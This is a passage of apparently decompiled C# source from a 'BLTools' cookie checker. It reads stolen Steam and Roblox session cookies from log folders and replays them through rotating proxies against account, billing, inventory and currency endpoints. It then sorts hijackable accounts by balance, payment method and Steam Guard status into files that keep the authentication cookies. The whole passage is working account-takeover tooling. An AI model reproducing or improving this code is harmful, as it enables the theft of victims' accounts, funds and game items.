											"-----Cookies for AUTH Steam-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											text2,
											"---------------------------\r\n\r\n"
										}));
										if (!(invp == "$0.00") && !(invp == "No info"))
										{
											Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\CSGO_Inventory_Price.txt", string.Concat(new string[]
											{
												link,
												"\r\nLogin: ",
												text10,
												"\r\nProfile: ",
												text11,
												"\r\nEmail: ",
												text14,
												"\r\nGuard: ",
												text13,
												"\r\nPayment method: ",
												text12,
												"\r\nBalance: ",
												balance,
												"\r\nCS:GO Inventory Price: ",
												invp,
												"\r\nDota2 Inventory Price: ",
												invp3,
												"\r\nTF2 Inventory Price: ",
												invp2,
												"\r\nRUST Inventory Price: ",
												invp4,
												"\r\n-----Inventory-----\r\n",
												invent,
												"-----Cookies for AUTH Steam-----\r\n",
												text3,
												"\r\n---------------------------\r\n",
												text2,
												"---------------------------\r\n\r\n"
											}));
											if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\CSGO Inventory Price\\"))
											{
												Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\CSGO Inventory Price\\");
											}
											Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
											{
												this.PathToFolder,
												"\\",
												text9,
												"\\CSGO Inventory Price\\[",
												invp,
												" CSGO (",
												MainWindow.Pars(invent, "Counter-Strike: Global Offensive (", ")", 0),
												" items)] [",
												text6,
												"].txt"
											}), string.Concat(new string[]
											{
												link,
												"\r\nLogin: ",
												text10,
												"\r\nProfile: ",
												text11,
												"\r\nEmail: ",
												text14,
												"\r\nGuard: ",
												text13,
												"\r\nPayment method: ",
												text12,
												"\r\nBalance: ",
												balance,
												"\r\nCS:GO Inventory Price: ",
												invp,
												"\r\nDota2 Inventory Price: ",
												invp3,
												"\r\nTF2 Inventory Price: ",
												invp2,
												"\r\nRUST Inventory Price: ",
												invp4,
												"\r\n-----Inventory-----\r\n",
												invent,
												"-----Cookies for AUTH Steam-----\r\n",
												text3,
												"\r\n---------------------------\r\n",
												text2,
												"---------------------------\r\n\r\n"
											}));
										}
										if (!(invp4 == "$0.00") && !(invp4 == "No info"))
										{
											Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\RUST_Inventory_Price.txt", string.Concat(new string[]
											{
												link,
												"\r\nLogin: ",
												text10,
												"\r\nProfile: ",
												text11,
												"\r\nEmail: ",
												text14,
												"\r\nGuard: ",
												text13,
												"\r\nPayment method: ",
												text12,
												"\r\nBalance: ",
												balance,
												"\r\nCS:GO Inventory Price: ",
												invp,
												"\r\nDota2 Inventory Price: ",
												invp3,
												"\r\nTF2 Inventory Price: ",
												invp2,
												"\r\nRUST Inventory Price: ",
												invp4,
												"\r\n-----Inventory-----\r\n",
												invent,
												"-----Cookies for AUTH Steam-----\r\n",
												text3,
												"\r\n---------------------------\r\n",
												text2,
												"---------------------------\r\n\r\n"
											}));
											if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\RUST Inventory Price\\"))
											{
												Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\RUST Inventory Price\\");
											}
											Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
											{
												this.PathToFolder,
												"\\",
												text9,
												"\\RUST Inventory Price\\[",
												invp,
												" RUST (",
												MainWindow.Pars(invent, "Rust (", ")", 0),
												" items)] [",
												text6,
												"].txt"
											}), string.Concat(new string[]
											{
												link,
												"\r\nLogin: ",
												text10,
												"\r\nProfile: ",
												text11,
												"\r\nEmail: ",
												text14,
												"\r\nGuard: ",
												text13,
												"\r\nPayment method: ",
												text12,
												"\r\nBalance: ",
												balance,
												"\r\nCS:GO Inventory Price: ",
												invp,
												"\r\nDota2 Inventory Price: ",
												invp3,
												"\r\nTF2 Inventory Price: ",
												invp2,
												"\r\nRUST Inventory Price: ",
												invp4,
												"\r\n-----Inventory-----\r\n",
												invent,
												"-----Cookies for AUTH Steam-----\r\n",
												text3,
												"\r\n---------------------------\r\n",
												text2,
												"---------------------------\r\n\r\n"
											}));
										}
										if (!(invp2 == "$0.00") && !(invp2 == "No info"))
										{
											Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\TF2_Inventory_Price.txt", string.Concat(new string[]
											{
												link,
												"\r\nLogin: ",
												text10,
												"\r\nProfile: ",
												text11,
												"\r\nEmail: ",
												text14,
												"\r\nGuard: ",
												text13,
												"\r\nPayment method: ",
												text12,
												"\r\nBalance: ",
												balance,
												"\r\nCS:GO Inventory Price: ",
												invp,
												"\r\nDota2 Inventory Price: ",
												invp3,
												"\r\nTF2 Inventory Price: ",
												invp2,
												"\r\nRUST Inventory Price: ",
												invp4,
												"\r\n-----Inventory-----\r\n",
												invent,
												"-----Cookies for AUTH Steam-----\r\n",
												text3,
												"\r\n---------------------------\r\n",
												text2,
												"---------------------------\r\n\r\n"
											}));
											if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\TF2 Inventory Price\\"))
											{
												Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\TF2 Inventory Price\\");
											}
											Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
											{
												this.PathToFolder,
												"\\",
												text9,
												"\\TF2 Inventory Price\\[",
												invp2,
												" TF2 (",
												MainWindow.Pars(invent, "Team Fortress 2 (", ")", 0),
												" items)] [",
												text6,
												"].txt"
											}), string.Concat(new string[]
											{
												link,
												"\r\nLogin: ",
												text10,
												"\r\nProfile: ",
												text11,
												"\r\nEmail: ",
												text14,
												"\r\nGuard: ",
												text13,
												"\r\nPayment method: ",
												text12,
												"\r\nBalance: ",
												balance,
												"\r\nCS:GO Inventory Price: ",
												invp,
												"\r\nDota2 Inventory Price: ",
												invp3,
												"\r\nTF2 Inventory Price: ",
												invp2,
												"\r\nRUST Inventory Price: ",
												invp4,
												"\r\n-----Inventory-----\r\n",
												invent,
												"-----Cookies for AUTH Steam-----\r\n",
												text3,
												"\r\n---------------------------\r\n",
												text2,
												"---------------------------\r\n\r\n"
											}));
										}
										if (!(invp3 == "$0.00") && !(invp3 == "No info"))
										{
											Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\Dota2_Inventory_Price.txt", string.Concat(new string[]
											{
												link,
												"\r\nLogin: ",
												text10,
												"\r\nProfile: ",
												text11,
												"\r\nEmail: ",
												text14,
												"\r\nGuard: ",
												text13,
												"\r\nPayment method: ",
												text12,
												"\r\nBalance: ",
												balance,
												"\r\nCS:GO Inventory Price: ",
												invp,
												"\r\nDota2 Inventory Price: ",
												invp3,
												"\r\nTF2 Inventory Price: ",
												invp2,
												"\r\nRUST Inventory Price: ",
												invp4,
												"\r\n-----Inventory-----\r\n",
												invent,
												"-----Cookies for AUTH Steam-----\r\n",
												text3,
												"\r\n---------------------------\r\n",
												text2,
												"---------------------------\r\n\r\n"
											}));
											if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Dota2 Inventory Price\\"))
											{
												Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Dota2 Inventory Price\\");
											}
											Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
											{
												this.PathToFolder,
												"\\",
												text9,
												"\\Dota2 Inventory Price\\[",
												invp3,
												" Dota2 (",
												MainWindow.Pars(invent, "Dota 2 (", ")", 0),
												" items)] [",
												text6,
												"].txt"
											}), string.Concat(new string[]
											{
												link,
												"\r\nLogin: ",
												text10,
												"\r\nProfile: ",
												text11,
												"\r\nEmail: ",
												text14,
												"\r\nGuard: ",
												text13,
												"\r\nPayment method: ",
												text12,
												"\r\nBalance: ",
												balance,
												"\r\nCS:GO Inventory Price: ",
												invp,
												"\r\nDota2 Inventory Price: ",
												invp3,
												"\r\nTF2 Inventory Price: ",
												invp2,
												"\r\nRUST Inventory Price: ",
												invp4,
												"\r\n-----Inventory-----\r\n",
												invent,
												"-----Cookies for AUTH Steam-----\r\n",
												text3,
												"\r\n---------------------------\r\n",
												text2,
												"---------------------------\r\n\r\n"
											}));
										}
									}
								}
								else
								{
									invent = "Inventory Empty\r\n";
									invp = "$0.00";
									invp2 = "$0.00";
									invp3 = "$0.00";
								}
								if (this.soft)
								{
									if (!(invp == "$0.00") || !(invp2 == "$0.00") || !(invp3 == "$0.00") || !invent.Contains("Inventory Empty") || (!(balance == "$0.00 USD") && !(balance == "0₫") && !(balance == "$0.00") && !(balance == "0,--€") && !(balance == "COL$ 0") && !(balance == "0 pуб.") && !(balance == "0,00 TL") && !(balance == "฿0.00") && !(balance == "P0.00") && !(balance == "0,00€") && !(balance == "0,00₴") && !(balance == "0,00zł") && !(balance == "R$ 0,00") && !(balance == "£0.00") && !(balance == "S$0.00") && !(balance == "S$0") && !(balance == "0.00 AED") && !(balance == "0₴") && !(balance == "0.00 KD")))
									{
										base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
										{
											System.Windows.Controls.TextBox textBox = this.textBox11;
											textBox.Text = string.Concat(new string[]
											{
												textBox.Text,
												"[Steam] : ",
												balance,
												" | CSGO Inventory Price: ",
												invp,
												" | Dota2 Inventory Price: ",
												invp3,
												" | TF2 Inventory Price: ",
												invp2,
												" | RUST Inventory Price: ",
												invp4,
												" | ",
												invent.Replace("\r\n", "  ").Replace("\t", ""),
												"\r\n"
											});
										}), Array.Empty<object>());
										if (MainWindow.steam_sfl)
										{
											this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
											{
												this.PathToFolder,
												"\\",
												text9,
												"\\[BLTools] Full Logs\\[",
												balance,
												"] [",
												invp,
												" csgo] [",
												invp3,
												" dota2] [",
												invp2,
												" tf2] ",
												folder
											}));
											string text16 = string.Concat(new string[]
											{
												this.PathToFolder,
												"\\",
												text9,
												"\\[BLTools] Full Logs\\[",
												balance,
												"] [",
												invp,
												" csgo] [",
												invp3,
												" dota2] [",
												invp2,
												" tf2] ",
												folder,
												"\\[BLTools] CheCkeR"
											});
											if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text16))
											{
												Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text16);
											}
											Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
											{
												text16,
												"\\[",
												balance,
												"] [",
												invp,
												" csgo] [",
												invp3,
												" dota2] [",
												invp2,
												" tf2] [",
												text6,
												"].txt"
											}), string.Concat(new string[]
											{
												link,
												"\r\nLogin: ",
												text10,
												"\r\nProfile: ",
												text11,
												"\r\nEmail: ",
												text14,
												"\r\nGuard: ",
												text13,
												"\r\nPayment method: ",
												text12,
												"\r\nBalance: ",
												balance,
												"\r\nCS:GO Inventory Price: ",
												invp,
												"\r\nDota2 Inventory Price: ",
												invp3,
												"\r\nTF2 Inventory Price: ",
												invp2,
												"\r\nRUST Inventory Price: ",
												invp4,
												"\r\n-----Inventory-----\r\n",
												invent,
												"-----Cookies for AUTH Steam-----\r\n",
												text3,
												"\r\n---------------------------\r\n",
												text2,
												"---------------------------\r\n\r\n"
											}));
											Alphaleonis.Win32.Filesystem.File.AppendAllText(text16 + "\\cookies_" + text6 + ".txt", text2);
										}
									}
									string text17 = this.resfold + "\\Steam Cookies";
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text17))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text17);
									}
									Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text17,
										"\\[",
										balance,
										"] [",
										invp,
										" csgo] [",
										invp3,
										" dota2] [",
										invp2,
										" tf2] [",
										text6,
										"].txt"
									}), text2);
									if (balance == "$0.00 USD" || balance == "0₫" || balance == "$0.00" || balance == "0,--€" || balance == "COL$ 0" || balance == "0 pуб." || balance == "0,00 TL" || balance == "฿0.00" || balance == "P0.00" || balance == "0,00€" || balance == "0,00₴" || balance == "0,00zł" || balance == "R$ 0,00" || balance == "£0.00" || balance == "S$0.00" || balance == "S$0" || balance == "0.00 AED" || balance == "0₴" || balance == "0.00 KD")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\NoBalance.txt", string.Concat(new string[]
										{
											link,
											"\r\nLogin: ",
											text10,
											"\r\nProfile: ",
											text11,
											"\r\nEmail: ",
											text14,
											"\r\nGuard: ",
											text13,
											"\r\nPayment method: ",
											text12,
											"\r\nBalance: ",
											balance,
											"\r\nCS:GO Inventory Price: ",
											invp,
											"\r\nDota2 Inventory Price: ",
											invp3,
											"\r\nTF2 Inventory Price: ",
											invp2,
											"\r\nRUST Inventory Price: ",
											invp4,
											"\r\n-----Inventory-----\r\n",
											invent,
											"-----Cookies for AUTH Steam-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											text2,
											"---------------------------\r\n\r\n"
										}));
									}
									else
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\Balance.txt", string.Concat(new string[]
										{
											link,
											"\r\nLogin: ",
											text10,
											"\r\nProfile: ",
											text11,
											"\r\nEmail: ",
											text14,
											"\r\nGuard: ",
											text13,
											"\r\nPayment method: ",
											text12,
											"\r\nBalance: ",
											balance,
											"\r\nCS:GO Inventory Price: ",
											invp,
											"\r\nDota2 Inventory Price: ",
											invp3,
											"\r\nTF2 Inventory Price: ",
											invp2,
											"\r\nRUST Inventory Price: ",
											invp4,
											"\r\n-----Inventory-----\r\n",
											invent,
											"-----Cookies for AUTH Steam-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											text2,
											"---------------------------\r\n\r\n"
										}));
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Balance\\"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Balance\\");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text9,
											"\\Balance\\[",
											balance,
											"] [",
											invp,
											" csgo] [",
											invp3,
											" dota2] [",
											invp2,
											" tf2] [",
											text6,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nLogin: ",
											text10,
											"\r\nProfile: ",
											text11,
											"\r\nEmail: ",
											text14,
											"\r\nGuard: ",
											text13,
											"\r\nPayment method: ",
											text12,
											"\r\nBalance: ",
											balance,
											"\r\nCS:GO Inventory Price: ",
											invp,
											"\r\nDota2 Inventory Price: ",
											invp3,
											"\r\nTF2 Inventory Price: ",
											invp2,
											"\r\nRUST Inventory Price: ",
											invp4,
											"\r\n-----Inventory-----\r\n",
											invent,
											"-----Cookies for AUTH Steam-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											text2,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text12 != "NoPaymentsMethod")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\PaymentMethod.txt", string.Concat(new string[]
										{
											link,
											"\r\nLogin: ",
											text10,
											"\r\nProfile: ",
											text11,
											"\r\nEmail: ",
											text14,
											"\r\nGuard: ",
											text13,
											"\r\nPayment method: ",
											text12,
											"\r\nBalance: ",
											balance,
											"\r\nCS:GO Inventory Price: ",
											invp,
											"\r\nDota2 Inventory Price: ",
											invp3,
											"\r\nTF2 Inventory Price: ",
											invp2,
											"\r\nRUST Inventory Price: ",
											invp4,
											"\r\n-----Inventory-----\r\n",
											invent,
											"-----Cookies for AUTH Steam-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											text2,
											"---------------------------\r\n\r\n"
										}));
									}
									if (a == "true")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\NoGuard.txt", string.Concat(new string[]
										{
											link,
											"\r\nLogin: ",
											text10,
											"\r\nProfile: ",
											text11,
											"\r\nEmail: ",
											text14,
											"\r\nGuard: ",
											text13,
											"\r\nPayment method: ",
											text12,
											"\r\nBalance: ",
											balance,
											"\r\nCS:GO Inventory Price: ",
											invp,
											"\r\nDota2 Inventory Price: ",
											invp3,
											"\r\nTF2 Inventory Price: ",
											invp2,
											"\r\nRUST Inventory Price: ",
											invp4,
											"\r\n-----Inventory-----\r\n",
											invent,
											"-----Cookies for AUTH Steam-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											text2,
											"---------------------------\r\n\r\n"
										}));
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\NoGuard\\"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\NoGuard\\");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text9,
											"\\NoGuard\\[",
											balance,
											"] [",
											invp,
											" csgo] [",
											invp3,
											" dota2] [",
											invp2,
											" tf2] [",
											text6,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nLogin: ",
											text10,
											"\r\nProfile: ",
											text11,
											"\r\nEmail: ",
											text14,
											"\r\nGuard: ",
											text13,
											"\r\nPayment method: ",
											text12,
											"\r\nBalance: ",
											balance,
											"\r\nCS:GO Inventory Price: ",
											invp,
											"\r\nDota2 Inventory Price: ",
											invp3,
											"\r\nTF2 Inventory Price: ",
											invp2,
											"\r\nRUST Inventory Price: ",
											invp4,
											"\r\n-----Inventory-----\r\n",
											invent,
											"-----Cookies for AUTH Steam-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											text2,
											"---------------------------\r\n\r\n"
										}));
									}
									if (a2 == "true")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\GuardEmail.txt", string.Concat(new string[]
										{
											link,
											"\r\nLogin: ",
											text10,
											"\r\nProfile: ",
											text11,
											"\r\nEmail: ",
											text14,
											"\r\nGuard: ",
											text13,
											"\r\nPayment method: ",
											text12,
											"\r\nBalance: ",
											balance,
											"\r\nCS:GO Inventory Price: ",
											invp,
											"\r\nDota2 Inventory Price: ",
											invp3,
											"\r\nTF2 Inventory Price: ",
											invp2,
											"\r\nRUST Inventory Price: ",
											invp4,
											"\r\n-----Inventory-----\r\n",
											invent,
											"-----Cookies for AUTH Steam-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											text2,
											"---------------------------\r\n\r\n"
										}));
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\GuardEmail\\"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\GuardEmail\\");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text9,
											"\\GuardEmail\\[",
											balance,
											"] [",
											invp,
											" csgo] [",
											invp3,
											" dota2] [",
											invp2,
											" tf2] [",
											text6,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nLogin: ",
											text10,
											"\r\nProfile: ",
											text11,
											"\r\nEmail: ",
											text14,
											"\r\nGuard: ",
											text13,
											"\r\nPayment method: ",
											text12,
											"\r\nBalance: ",
											balance,
											"\r\nCS:GO Inventory Price: ",
											invp,
											"\r\nDota2 Inventory Price: ",
											invp3,
											"\r\nTF2 Inventory Price: ",
											invp2,
											"\r\nRUST Inventory Price: ",
											invp4,
											"\r\n-----Inventory-----\r\n",
											invent,
											"-----Cookies for AUTH Steam-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											text2,
											"---------------------------\r\n\r\n"
										}));
									}
									if (a3 == "true")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\GuardMobile.txt", string.Concat(new string[]
										{
											link,
											"\r\nLogin: ",
											text10,
											"\r\nProfile: ",
											text11,
											"\r\nEmail: ",
											text14,
											"\r\nGuard: ",
											text13,
											"\r\nPayment method: ",
											text12,
											"\r\nBalance: ",
											balance,
											"\r\nCS:GO Inventory Price: ",
											invp,
											"\r\nDota2 Inventory Price: ",
											invp3,
											"\r\nTF2 Inventory Price: ",
											invp2,
											"\r\nRUST Inventory Price: ",
											invp4,
											"\r\n-----Inventory-----\r\n",
											invent,
											"-----Cookies for AUTH Steam-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											text2,
											"---------------------------\r\n\r\n"
										}));
									}
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.steamCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000019 RID: 25 RVA: 0x00006748 File Offset: 0x00004948
		private string RobloxChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.AddHeader("Accept", "application/json, text/plain, */*");
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 YaBrowser/21.11.3.940 Yowser/2.5 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("roblox.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.roblox_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey(".ROBLOSECURITY"))
						{
							result = "false";
							break;
						}
						string text3 = httpRequest.Get("https://www.roblox.com/my/settings/json", null).ToString();
						if (text3.Contains("\"UserId\":"))
						{
							string text4 = this.resfold + "\\Roblox";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string text5 = MainWindow.Pars(text3, "\"DisplayName\":\"", "\"", 0);
							string text6 = MainWindow.Pars(text3, "\"UserId\":", ",", 0);
							string id = "https://www.roblox.com/users/" + text6 + "/profile";
							string premium = MainWindow.Pars(text3, "\"IsPremium\":", ",", 0);
							if (premium == "true")
							{
								text3 = httpRequest.Get("https://premiumfeatures.roblox.com/v1/users/" + text6 + "/subscriptions", null).ToString();
								string premium2 = MainWindow.Pars(text3, "\"subscriptionName\":\"", "\"", 0);
								premium = premium2;
							}
							text3 = httpRequest.Get("https://billing.roblox.com/v1/credit", null).ToString();
							string balance = MainWindow.Pars(text3, "\"balance\":", ",", 0);
							balance = this.getBalance(balance);
							text3 = httpRequest.Get("https://economy.roblox.com/v1/users/" + text6 + "/currency", null).ToString();
							string robux = MainWindow.Pars(text3, "{\"robux\":", "}", 0);
							text3 = httpRequest.Get("https://inventory.roblox.com/v1/users/" + text6 + "/assets/collectibles?sortOrder=Asc&limit=100", null).ToString();
							string[] array4 = text3.Substrings("\"recentAveragePrice\":", ",", StringComparison.Ordinal);
							int rap = 0;
							for (int i = 0; i < array4.Length; i++)
							{
								if (array4[i] != "null")
								{
									rap += Convert.ToInt32(array4[i]);
								}
							}
							if (this.soft)
							{
								if (!(robux == "0") || !(balance == "0") || rap != 0 || premium.Contains("Premium"))
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[Roblox] : Robux: ",
											robux,
											" | RAP: ",
											rap.ToString(),
											" | Balance: $",
											balance,
											" | Premium: ",
											premium,
											" | ",
											id,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.roblox_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[Robux ",
											robux,
											"] [Rap ",
											rap.ToString(),
											"] ",
											folder
										}));
										string text7 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[Robux ",
											robux,
											"] [Rap ",
											rap.ToString(),
											"] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text7))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text7);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text7,
											"\\[",
											robux,
											" robux] [",
											rap.ToString(),
											" rap] [$",
											balance,
											"] [",
											text6,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nUsername: ",
											text5,
											"\r\nProfile: ",
											id,
											"\r\nPremium: ",
											premium,
											"\r\nRobux: ",
											robux,
											"\r\nRAP: ",
											rap.ToString(),
											"\r\nBalance: $",
											balance,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text7 + "\\cookies_" + text6 + ".txt", text);
									}
								}
								string text8 = this.resfold + "\\Roblox Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text8))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text8);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text8,
									"\\[",
									robux,
									" robux] [",
									rap.ToString(),
									" rap] [$",
									balance,
									"] [",
									text6,
									"].txt"
								}), text);
								if (robux == "0")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoRobux.txt", string.Concat(new string[]
									{
										link,
										"\r\nUsername: ",
										text5,
										"\r\nProfile: ",
										id,
										"\r\nPremium: ",
										premium,
										"\r\nRobux: ",
										robux,
										"\r\nRAP: ",
										rap.ToString(),
										"\r\nBalance: $",
										balance,
